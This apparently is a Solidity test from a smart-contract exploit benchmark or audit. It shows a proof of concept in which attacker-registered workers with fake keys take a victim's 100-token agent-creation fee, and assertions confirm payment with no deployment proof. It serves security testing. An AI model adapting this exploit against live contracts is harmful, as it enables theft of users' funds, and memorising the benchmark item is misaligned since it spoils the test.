// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_467_L03_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    uint256 constant COST = 100e18;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _registerWorkers(uint256 n) private returns (address[] memory workers) {
        workers = new address[](n);
        for (uint256 i = 0; i < n; i++) {
            address w = vm.addr(0xB0B + i);
            workers[i] = w;
            _attacker(w);
            vm.prank(w);
            blueprint.setWorkerPublicKey(abi.encodePacked("fakekey", i));
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        _setupPayment();

        address victim = address(0xCAFE);
        _victim(victim);
        _protocol(address(blueprint));

        mockToken.mint(victim, COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), COST);

        address[] memory workers = _registerWorkers(3);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "encrypted-proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, proposal, workers[0], url, address(mockToken)
        );

        assertEq(mockToken.balanceOf(victim), 0, "victim paid");
        assertEq(mockToken.balanceOf(FEE_WALLET), COST, "fee wallet received");
        assertEq(blueprint.getDeploymentProof(requestID), "", "no proof submitted");
    }
}
